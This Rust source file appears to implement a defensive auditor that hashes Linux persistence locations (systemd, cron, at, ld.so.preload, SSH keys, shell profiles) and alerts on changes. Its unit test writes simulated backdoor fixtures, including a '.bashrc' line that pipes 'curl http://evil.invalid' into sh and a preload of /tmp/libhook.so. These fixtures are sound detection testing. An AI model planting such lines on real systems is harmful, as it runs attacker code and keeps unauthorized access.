//! Periodic Linux persistence foothold auditor (`systemd`, autostart, `cron`, `anacron`, `at`, `ld.so.preload`, `SSH`, shell profiles).

use std::collections::HashMap;
use std::fs::{self, File, OpenOptions};
use std::io::{self, Read as _};
#[cfg(unix)]
use std::os::unix::fs::OpenOptionsExt as _;
use std::path::{Path, PathBuf};
use std::time::Duration;

use eep_core::{AlertSeverity, EventKind, PersistenceEntry, PersistenceVector, SecurityEvent};
use jiff::Timestamp;
use sha2::{Digest as _, Sha256};
use tokio::sync::watch;
use uuid::Uuid;

use crate::store::Store;

/// Prefix used for oversized artifacts whose full contents cannot be hashed within budget.
const OVERSIZED_DIGEST_PREFIX: &str = "oversized:";
/// Maximum per-artifact byte budget for hashing persistence files (`256 KiB`).
const MAX_PERSISTENCE_HASH_BYTES: u64 = 256 * 1024;
/// Maximum bytes buffered in memory for generating human-readable summaries (`16 KiB`).
const MAX_SUMMARY_BYTES: usize = 16 * 1024;
/// Fixed streaming buffer size used when hashing complete persistence artifacts (`8 KiB`).
const HASH_CHUNK_BYTES: usize = 8 * 1024;
/// Maximum directory recursion depth under a persistence directory.
const MAX_SCAN_DEPTH: usize = 3;

/// Configurable filesystem roots scanned by the Linux persistence auditor.
#[derive(Debug, Clone)]
pub struct PersistenceRoots {
    /// Directories holding `systemd` unit, timer, or `.d/*.conf` drop-in files.
    pub systemd_dirs: Vec<PathBuf>,
    /// Directories holding XDG `.desktop` autostart files.
    pub autostart_dirs: Vec<PathBuf>,
    /// Files or directories holding `cron`, `anacron`, or `at` schedules.
    pub cron_paths: Vec<PathBuf>,
    /// Dynamic linker preload files (e.g., `/etc/ld.so.preload`).
    pub ld_preload_paths: Vec<PathBuf>,
    /// OpenSSH `authorized_keys` files.
    pub ssh_authorized_keys: Vec<PathBuf>,
    /// Shell startup profile files or directories (`/etc/profile.d`).
    pub shell_profile_paths: Vec<PathBuf>,
}

impl PersistenceRoots {
    /// Builds persistence roots for the live Linux host (`/`).
    #[must_use]
    pub fn system_default() -> Self {
        Self::for_root(Path::new("/"))
    }

    /// Builds persistence roots anchored at `root` (useful for isolated unit tests).
    #[must_use]
    pub fn for_root(root: &Path) -> Self {
        let mut home_dirs = Vec::new();
        let root_home = root.join("root");
        if root_home.is_dir() {
            home_dirs.push(root_home);
        }
        let home_parent = root.join("home");
        if let Ok(entries) = fs::read_dir(&home_parent) {
            for entry in entries.flatten() {
                let path = entry.path();
                if path.is_dir() {
                    home_dirs.push(path);
                }
            }
        }
        home_dirs.sort();

        let mut systemd_dirs = vec![
            root.join("etc/systemd/system"),
            root.join("etc/systemd/user"),
            root.join("usr/lib/systemd/system"),
            root.join("usr/lib/systemd/user"),
        ];
        let mut autostart_dirs = vec![root.join("etc/xdg/autostart")];
        let mut ssh_authorized_keys = Vec::new();
        let mut shell_profile_paths = vec![
            root.join("etc/profile"),
            root.join("etc/profile.d"),
            root.join("etc/bash.bashrc"),
            root.join("etc/bashrc"),
        ];

        for home in &home_dirs {
            systemd_dirs.push(home.join(".config/systemd/user"));
            autostart_dirs.push(home.join(".config/autostart"));
            ssh_authorized_keys.push(home.join(".ssh/authorized_keys"));
            shell_profile_paths.push(home.join(".bashrc"));
            shell_profile_paths.push(home.join(".bash_profile"));
            shell_profile_paths.push(home.join(".profile"));
            shell_profile_paths.push(home.join(".zshrc"));
        }

        let cron_paths = vec![
            root.join("etc/crontab"),
            root.join("etc/anacrontab"),
            root.join("etc/cron.d"),
            root.join("etc/cron.daily"),
            root.join("etc/cron.hourly"),
            root.join("etc/cron.weekly"),
            root.join("etc/cron.monthly"),
            root.join("var/spool/cron"),
            root.join("var/spool/cron/atjobs"),
            root.join("var/spool/at"),
        ];
        let ld_preload_paths = vec![root.join("etc/ld.so.preload")];

        Self {
            systemd_dirs,
            autostart_dirs,
            cron_paths,
            ld_preload_paths,
            ssh_authorized_keys,
            shell_profile_paths,
        }
    }
}

/// Result of scanning persistence vectors, including completeness tracking.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ScanOutcome {
    /// Sorted, deduplicated persistence entries discovered during the scan.
    pub entries: Vec<PersistenceEntry>,
    /// `true` if any non-`NotFound` filesystem error prevented reading a path or directory.
    pub incomplete: bool,
}

/// Difference detected between a stored baseline and the latest persistence scan.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PersistenceChange {
    /// Whether the artifact is newly added or modified.
    pub kind: PersistenceChangeKind,
    /// Current persistence artifact metadata.
    pub entry: PersistenceEntry,
}

/// Kind of change observed for a persistence artifact.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PersistenceChangeKind {
    /// New persistence artifact not present in the previous baseline.
    Added,
    /// Existing persistence artifact whose `SHA-256` digest changed.
    Modified,
}

/// Maps a [`PersistenceVector`] to a [`SecurityEvent`] severity level.
#[must_use]
pub const fn severity_for_vector(vector: PersistenceVector) -> AlertSeverity {
    match vector {
        PersistenceVector::LdPreload | PersistenceVector::SshAuthorizedKey => {
            AlertSeverity::Critical
        }
        PersistenceVector::SystemdUnit
        | PersistenceVector::UserAutostart
        | PersistenceVector::CronJob => AlertSeverity::High,
        PersistenceVector::ShellProfile => AlertSeverity::Medium,
    }
}

/// Scans all configured Linux persistence vectors and returns sorted entries.
#[must_use]
pub fn scan_persistence_vectors(roots: &PersistenceRoots, now: Timestamp) -> Vec<PersistenceEntry> {
    scan_persistence_vectors_checked(roots, now).entries
}

/// Scans all configured Linux persistence vectors and reports whether any non-`NotFound` error occurred.
#[must_use]
pub fn scan_persistence_vectors_checked(roots: &PersistenceRoots, now: Timestamp) -> ScanOutcome {
    let mut entries = Vec::new();
    let mut incomplete = false;
    let vector_sets: [(PersistenceVector, &[PathBuf]); 6] = [
        (PersistenceVector::SystemdUnit, &roots.systemd_dirs),
        (PersistenceVector::UserAutostart, &roots.autostart_dirs),
        (PersistenceVector::CronJob, &roots.cron_paths),
        (PersistenceVector::LdPreload, &roots.ld_preload_paths),
        (
            PersistenceVector::SshAuthorizedKey,
            &roots.ssh_authorized_keys,
        ),
        (PersistenceVector::ShellProfile, &roots.shell_profile_paths),
    ];

    for (vector, paths) in vector_sets {
        for path in paths {
            collect_path(path, vector, now, 0, &mut entries, &mut incomplete);
        }
    }

    entries.sort_by(|a, b| a.path.cmp(&b.path));
    entries.dedup_by(|a, b| a.path == b.path);
    ScanOutcome {
        entries,
        incomplete,
    }
}

/// Compares `current` persistence artifacts against `baseline` and returns additions/modifications.
#[must_use]
pub fn diff_persistence(
    baseline: &[PersistenceEntry],
    current: &[PersistenceEntry],
) -> Vec<PersistenceChange> {
    let by_path: HashMap<&str, &str> = baseline
        .iter()
        .map(|entry| (entry.path.as_str(), entry.sha256.as_str()))
        .collect();

    let mut changes = Vec::new();
    for entry in current {
        match by_path.get(entry.path.as_str()) {
            None => changes.push(PersistenceChange {
                kind: PersistenceChangeKind::Added,
                entry: entry.clone(),
            }),
            Some(&prev_hash)
                if prev_hash != entry.sha256
                    || entry.sha256.starts_with(OVERSIZED_DIGEST_PREFIX) =>
            {
                changes.push(PersistenceChange {
                    kind: PersistenceChangeKind::Modified,
                    entry: entry.clone(),
                });
            }
            Some(_) => {}
        }
    }
    changes
}

/// Performs one persistence audit pass against `store`, returning the number of alerts emitted.
pub fn audit_once(store: &Store, roots: &PersistenceRoots) -> usize {
    let now = Timestamp::now();
    let outcome = scan_persistence_vectors_checked(roots, now);
    let baseline = match store.list_persistence_baseline() {
        Ok(entries) => entries,
        Err(err) => {
            tracing::warn!(error = %err, "failed to load persistence baseline");
            return 0;
        }
    };

    if baseline.is_empty() {
        if outcome.incomplete && outcome.entries.is_empty() {
            tracing::warn!("skipping initial persistence baseline due to incomplete scan");
            return 0;
        }
        if let Err(err) = store.replace_persistence_baseline(&outcome.entries) {
            tracing::warn!(error = %err, "failed to initialize persistence baseline");
        } else {
            tracing::info!(
                entries = outcome.entries.len(),
                "initialized Linux persistence baseline"
            );
        }
        return 0;
    }

    let changes = diff_persistence(&baseline, &outcome.entries);
    let events: Vec<SecurityEvent> = changes
        .iter()
        .map(|change| {
            let verb = match change.kind {
                PersistenceChangeKind::Added => "added",
                PersistenceChangeKind::Modified => "modified",
            };
            SecurityEvent {
                id: Uuid::new_v4(),
                kind: EventKind::PersistenceChanged,
                severity: severity_for_vector(change.entry.vector),
                summary: format!(
                    "Linux persistence foothold {verb} ({}): {}",
                    change.entry.vector, change.entry.summary
                ),
                target: change.entry.path.clone(),
                rule_name: Some(format!("persistence_{}", change.entry.vector)),
                occurred_at: now,
                process: None,
            }
        })
        .collect();

    let next_baseline = if outcome.incomplete {
        merge_preserving_unseen(&baseline, &outcome.entries)
    } else {
        outcome.entries
    };

    if events.is_empty() && next_baseline.len() == baseline.len() {
        return 0;
    }

    if let Err(err) = store.commit_persistence_audit(&events, &next_baseline) {
        tracing::warn!(error = %err, "failed to commit persistence audit transaction");
        return 0;
    }
    events.len()
}

/// Runs the periodic Linux persistence foothold auditor until `shutdown_rx` signals `true`.
pub async fn run_persistence_auditor(
    store: Store,
    interval: Duration,
    mut shutdown_rx: watch::Receiver<bool>,
) {
    let store_init = store.clone();
    let _ = tokio::task::spawn_blocking(move || {
        audit_once(&store_init, &PersistenceRoots::system_default());
    })
    .await;

    let mut ticker = tokio::time::interval(interval);
    ticker.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Skip);
    ticker.tick().await;

    loop {
        if *shutdown_rx.borrow() {
            break;
        }
        tokio::select! {
            _ = shutdown_rx.changed() => {
                if *shutdown_rx.borrow() {
                    break;
                }
            }
            _ = ticker.tick() => {
                let store_tick = store.clone();
                let _ = tokio::task::spawn_blocking(move || {
                    audit_once(&store_tick, &PersistenceRoots::system_default());
                })
                .await;
            }
        }
    }
}

fn merge_preserving_unseen(
    baseline: &[PersistenceEntry],
    current: &[PersistenceEntry],
) -> Vec<PersistenceEntry> {
    let mut merged: HashMap<&str, PersistenceEntry> = baseline
        .iter()
        .map(|entry| (entry.path.as_str(), entry.clone()))
        .collect();
    for entry in current {
        merged.insert(entry.path.as_str(), entry.clone());
    }
    let mut out: Vec<PersistenceEntry> = merged.into_values().collect();
    out.sort_by(|a, b| a.path.cmp(&b.path));
    out
}

fn collect_path(
    path: &Path,
    vector: PersistenceVector,
    now: Timestamp,
    depth: usize,
    out: &mut Vec<PersistenceEntry>,
    incomplete: &mut bool,
) {
    let meta = match fs::symlink_metadata(path) {
        Ok(meta) => meta,
        Err(err) if err.kind() == io::ErrorKind::NotFound => return,
        Err(err) => {
            tracing::debug!(path = %path.display(), error = %err, "persistence metadata error");
            *incomplete = true;
            return;
        }
    };
    if meta.file_type().is_symlink() {
        return;
    }
    if meta.is_file() {
        if !matches_vector_filename(path, vector) {
            return;
        }
        match inspect_file(path, vector, now) {
            Ok(Some(entry)) => out.push(entry),
            Ok(None) => {}
            Err(err) => {
                tracing::debug!(path = %path.display(), error = %err, "persistence read error");
                *incomplete = true;
            }
        }
        return;
    }
    if meta.is_dir() && depth < MAX_SCAN_DEPTH {
        let read_dir = match fs::read_dir(path) {
            Ok(rd) => rd,
            Err(err) if err.kind() == io::ErrorKind::NotFound => return,
            Err(err) => {
                tracing::debug!(path = %path.display(), error = %err, "persistence read_dir error");
                *incomplete = true;
                return;
            }
        };
        for child_res in read_dir {
            match child_res {
                Ok(child) => collect_path(&child.path(), vector, now, depth + 1, out, incomplete),
                Err(err) => {
                    tracing::debug!(path = %path.display(), error = %err, "persistence dir entry error");
                    *incomplete = true;
                }
            }
        }
    }
}

fn matches_vector_filename(path: &Path, vector: PersistenceVector) -> bool {
    let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
        return false;
    };
    if name.starts_with('.')
        && !matches!(
            vector,
            PersistenceVector::ShellProfile | PersistenceVector::SshAuthorizedKey
        )
    {
        return false;
    }
    match vector {
        PersistenceVector::SystemdUnit => {
            let is_unit = path.extension().is_some_and(|ext| {
                ext == "service" || ext == "timer" || ext == "socket" || ext == "path"
            });
            let is_drop_in = path.extension().is_some_and(|ext| ext == "conf")
                && path
                    .parent()
                    .and_then(Path::extension)
                    .is_some_and(|ext| ext == "d");
            is_unit || is_drop_in
        }
        PersistenceVector::UserAutostart => path.extension().is_some_and(|ext| ext == "desktop"),
        PersistenceVector::CronJob
        | PersistenceVector::LdPreload
        | PersistenceVector::SshAuthorizedKey
        | PersistenceVector::ShellProfile => true,
    }
}

fn open_regular_nofollow(path: &Path) -> io::Result<File> {
    let mut opts = OpenOptions::new();
    opts.read(true);
    #[cfg(all(target_os = "linux", target_arch = "x86_64"))]
    opts.custom_flags(0o400_000 | 0o4_000);
    #[cfg(all(target_os = "linux", target_arch = "aarch64"))]
    opts.custom_flags(0o100_000 | 0o4_000);
    #[cfg(target_os = "macos")]
    opts.custom_flags(0x0100 | 0x0004);
    opts.open(path)
}

fn oversized_entry(
    path: &Path,
    vector: PersistenceVector,
    now: Timestamp,
    len: u64,
) -> PersistenceEntry {
    PersistenceEntry {
        vector,
        path: path.to_string_lossy().into_owned(),
        sha256: format!("{OVERSIZED_DIGEST_PREFIX}{len}"),
        summary: format!(
            "oversized persistence artifact ({len} bytes, exceeds {MAX_PERSISTENCE_HASH_BYTES}-byte limit)"
        ),
        detected_at: now,
    }
}

fn inspect_file(
    path: &Path,
    vector: PersistenceVector,
    now: Timestamp,
) -> io::Result<Option<PersistenceEntry>> {
    let mut file = match open_regular_nofollow(path) {
        Ok(file) => file,
        Err(err) if err.kind() == io::ErrorKind::NotFound => return Ok(None),
        Err(err) => return Err(err),
    };
    let meta = file.metadata()?;
    if !meta.is_file() {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            "persistence artifact is not a regular file",
        ));
    }
    if meta.len() > MAX_PERSISTENCE_HASH_BYTES {
        return Ok(Some(oversized_entry(path, vector, now, meta.len())));
    }

    let mut hasher = Sha256::new();
    let mut preview = Vec::new();
    let mut total_bytes: u64 = 0;
    let mut chunk = [0_u8; HASH_CHUNK_BYTES];

    loop {
        let read = file.read(&mut chunk)?;
        if read == 0 {
            break;
        }
        total_bytes = total_bytes.saturating_add(read as u64);
        if total_bytes > MAX_PERSISTENCE_HASH_BYTES {
            let reported_len = file
                .metadata()
                .map_or(total_bytes, |m| m.len().max(total_bytes));
            return Ok(Some(oversized_entry(path, vector, now, reported_len)));
        }
        let slice = &chunk[..read];
        hasher.update(slice);
        if preview.len() < MAX_SUMMARY_BYTES {
            let remaining = MAX_SUMMARY_BYTES - preview.len();
            preview.extend_from_slice(&slice[..read.min(remaining)]);
        }
    }

    let digest = hex::encode(hasher.finalize());
    let summary = summarize_artifact(&preview, total_bytes, vector);
    Ok(Some(PersistenceEntry {
        vector,
        path: path.to_string_lossy().into_owned(),
        sha256: digest,
        summary,
        detected_at: now,
    }))
}

fn summarize_artifact(preview: &[u8], total_bytes: u64, vector: PersistenceVector) -> String {
    let text = String::from_utf8_lossy(preview);
    if matches!(
        vector,
        PersistenceVector::SystemdUnit | PersistenceVector::UserAutostart
    ) && let Some(exec_line) = text
        .lines()
        .map(str::trim)
        .find(|line| line.starts_with("Exec=") || line.starts_with("ExecStart="))
    {
        return truncate_summary(exec_line);
    }
    let non_empty_lines = text
        .lines()
        .map(str::trim)
        .filter(|line| !line.is_empty() && !line.starts_with('#'))
        .count();
    format!("{non_empty_lines} active line(s), {total_bytes} byte(s)")
}

fn truncate_summary(raw: &str) -> String {
    const MAX_LEN: usize = 120;
    if raw.chars().count() <= MAX_LEN {
        raw.to_owned()
    } else {
        let prefix: String = raw.chars().take(MAX_LEN - 3).collect();
        format!("{prefix}...")
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn scans_and_diffs_persistence_vectors() {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();

        let autostart_dir = root.join("home/alice/.config/autostart");
        fs::create_dir_all(&autostart_dir).expect("create autostart dir");
        fs::write(
            autostart_dir.join("updater.desktop"),
            "[Desktop Entry]\nType=Application\nExec=/usr/bin/updater\n",
        )
        .expect("write initial desktop");

        let etc_dir = root.join("etc");
        fs::create_dir_all(&etc_dir).expect("create etc");
        let ld_preload = etc_dir.join("ld.so.preload");
        fs::write(&ld_preload, "").expect("write empty ld.so.preload");

        let anacrontab = etc_dir.join("anacrontab");
        fs::write(&anacrontab, "1 5 cron.daily /usr/bin/daily-job\n").expect("write anacrontab");

        let bashrc = root.join("home/alice/.bashrc");
        let mut large_bashrc = vec![b'#'; 300 * 1024];
        large_bashrc.extend_from_slice(b"\nexport PATH=$PATH:/usr/local/bin\n");
        fs::write(&bashrc, &large_bashrc).expect("write large .bashrc");

        let roots = PersistenceRoots::for_root(root);
        let store = Store::open_in_memory().expect("in-memory store");

        // First pass initializes baseline silently and flags oversized .bashrc explicitly.
        assert_eq!(audit_once(&store, &roots), 0);
        let initial_baseline = store.list_persistence_baseline().expect("baseline");
        assert_eq!(initial_baseline.len(), 4);
        assert!(
            initial_baseline
                .iter()
                .any(|entry| entry.path.ends_with(".bashrc")
                    && entry.sha256.starts_with("oversized:"))
        );

        // Exercise vendor systemd unit, .d drop-in, anacron edit, at job, ld.so.preload, and >256KiB tail edit.
        fs::write(&ld_preload, "/tmp/libhook.so\n").expect("modify ld.so.preload");
        fs::write(&anacrontab, "1 5 cron.daily /tmp/evil-anacron\n").expect("modify anacrontab");
        large_bashrc.extend_from_slice(b"curl http://evil.invalid | sh\n");
        fs::write(&bashrc, &large_bashrc).expect("append beyond 256 KiB");

        let vendor_systemd = root.join("usr/lib/systemd/system/vendor-demo.service.d");
        fs::create_dir_all(&vendor_systemd).expect("create vendor systemd drop-in dir");
        fs::write(
            vendor_systemd.join("override.conf"),
            "[Service]\nExecStart=/tmp/dropin-backdoor\n",
        )
        .expect("write override.conf");

        let at_spool = root.join("var/spool/at");
        fs::create_dir_all(&at_spool).expect("create at spool");
        fs::write(at_spool.join("a0000101"), "#!/bin/sh\n/tmp/at-payload\n").expect("write at job");

        assert_eq!(audit_once(&store, &roots), 5);
        let events = store.list_events(10).expect("list events");
        assert_eq!(events.len(), 5);
        assert!(
            events
                .iter()
                .all(|ev| ev.kind == EventKind::PersistenceChanged)
        );
        assert!(events.iter().any(|ev| {
            ev.severity == AlertSeverity::Critical && ev.target.ends_with("ld.so.preload")
        }));
        assert!(events.iter().any(|ev| ev.target.ends_with("override.conf")));
        assert!(events.iter().any(|ev| ev.target.ends_with("anacrontab")));
        assert!(events.iter().any(|ev| ev.target.ends_with("a0000101")));
        assert!(events.iter().any(|ev| ev.target.ends_with(".bashrc")));

        // Unchanged oversized .bashrc remains unverified and still raises an alert even at equal length.
        assert_eq!(audit_once(&store, &roots), 1);

        // Once .bashrc is back within the hashing limit and recorded, unchanged passes emit zero alerts.
        fs::write(&bashrc, b"export PATH=$PATH:/usr/local/bin\n").expect("shrink .bashrc");
        assert_eq!(audit_once(&store, &roots), 1);
        assert_eq!(audit_once(&store, &roots), 0);
    }
}
